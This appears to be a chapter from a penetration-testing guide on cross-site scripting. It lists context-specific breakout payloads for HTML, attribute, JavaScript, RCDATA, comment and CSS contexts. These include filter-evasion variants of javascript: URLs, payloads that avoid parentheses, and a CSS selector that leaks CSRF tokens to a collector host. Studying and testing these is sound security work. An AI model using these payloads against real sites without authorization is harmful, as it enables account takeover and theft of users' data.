# 02 · Contexts & breakouts (reflected / stored)

`bin/xss-probe` gives you `contexts` and `survive` (unencoded chars). Pick the breakout
for that exact context. Never spray generic payloads.

## HTML text (`html-text`, `tag-inner`)
- Needs `<`. Payloads: `<img src=x onerror=alert(document.domain)>`, `<svg onload=...>`,
  `<details open ontoggle=...>`, or a custom tag `<xss autofocus tabindex=1 onfocus=...>`.
- If only `<` survives but `>` is encoded, an unclosed tag swallows the following markup:
  `<img src=x onerror=alert(1) x=`.
- `tag-inner` (inside `<tag ...HERE>`): inject an attribute directly: ` onfocus=alert(1) autofocus`.

## Attribute values
- **Double-quoted** `attr-double`: needs `"` → `" autofocus onfocus=alert(1) x="`. Without
  `"`, try `>` (if attribute parsing lets you close the tag): `"><svg onload=...>`.
- **Single-quoted**: the same with `'`.
- **Unquoted**: a space ends the value → ` onmouseover=alert(1)`. If spaces are filtered,
  use `/` or tab/newline/formfeed (`%09 %0a %0c`) as separators.
- **Hidden input**: `<input type=hidden value="X">` → `accesskey=X onclick=alert(1)`
  (needs a user keypress, which lowers severity). In modern Chrome, the `popover`-based
  tricks let some hidden elements fire `onbeforetoggle`/`ontoggle`; test them.
- **Dangerous attributes** (`href`, `src`, `action`, `formaction`, `data`, `srcdoc`, `xlink:href`):
  - URL attrs: `javascript:alert(document.domain)`. If the server only checks the start,
    try leading spaces or control chars `%01-%20`, `java%09script:`, `JaVaScRiPt:`,
    `&#106;avascript:`, `javascript&colon;`, or `javascript:/*https://allowed.com*/alert(1)`.
  - `srcdoc`: HTML-entity-encoded markup executes: `&lt;img src=x onerror=alert(1)&gt;`.
  - Event handler attribute (`onclick="go('X')"`): **HTML entities are decoded before JS
    runs**, so `&apos;);alert(1);//` breaks out even when `'` is "encoded" as `&#39;`.
  - `style`: modern browsers have no `expression()`. Use the style attribute for CSS
    injection or exfil instead; it's not XSS.
- Tag that reaches `<meta http-equiv=refresh content="0;url=X">` → `javascript:` (some
  browsers block this) or a data URI.

## JavaScript contexts
- **String `'...'`/`"..."`**: break out with the quote → `';alert(1)//`. If the quote is
  escaped with `\` but backslash itself isn't, `\';alert(1)//` makes the escape escape itself.
  If quotes are encoded, end the script block instead: `</script><svg onload=alert(1)>`
  (the HTML parser closes the script before JS parsing).
- **Template literal**: `${alert(1)}` (needs `$`, `{`, `}`), or break out with `` ` ``.
- **Inside a JS expression without quotes** (`js-code`, e.g. `var n=X;`): `alert(1)`,
  `-alert(1)-`, `1;alert(1)`.
- **JSON in a `<script>` block** (`json?`): `</script>` breaks out if `<` and `/` survive.
  Most serializers escape `<` as `<`; check.
- **Inside a JS comment**: a newline (`%0a`, ` `) or `*/`.
- Arithmetic tricks when `;` is blocked: `'-alert(1)-'`, `'+alert(1)+'`, `'*alert(1)*'`.
- No parentheses: ``alert`1` ``, `onerror=alert;throw 1`, `throw onerror=alert,1`,
  `[1].find(alert)`, ``Function`a${'alert\x281\x29'}` ``... ``` `` ```, or `location='javascript:alert\x281\x29'`.

## RCDATA (`textarea`, `title`) and raw text (`style`, `script`, `noscript`, `xmp`, `iframe`, `noembed`, `noframes`)
- You must close the element: `</textarea><img src=x onerror=alert(1)>`. The closing tag
  is case-insensitive, and some filters miss `</TEXTAREA >` or `</textarea\n>`.

## HTML comment
- `--><img src=x onerror=alert(1)>`. Note the parser quirk that `--!>` also closes a comment.

## CSS context
- `</style><img src=x onerror=...>`. If you can't escape, you have CSS injection: attribute
  selector exfiltration of CSRF tokens (`input[value^=a]{background:url(//collector/a)}`),
  plus `@import` chains. It's a separate, lower-severity finding, but sometimes a chain step.

## Reading "encoded" correctly
- Encoded once ≠ safe everywhere. A value HTML-encoded in an attribute that's later read
  by JS and written to `innerHTML` is DOM XSS (chapter 03).
- Check **all** occurrences. The same param often reflects in several places, and only
  one of them is unencoded.
- Check the response `Content-Type`. JSON with `text/html`, or a missing
  `X-Content-Type-Options` on an endpoint reachable by navigation, can render as HTML.
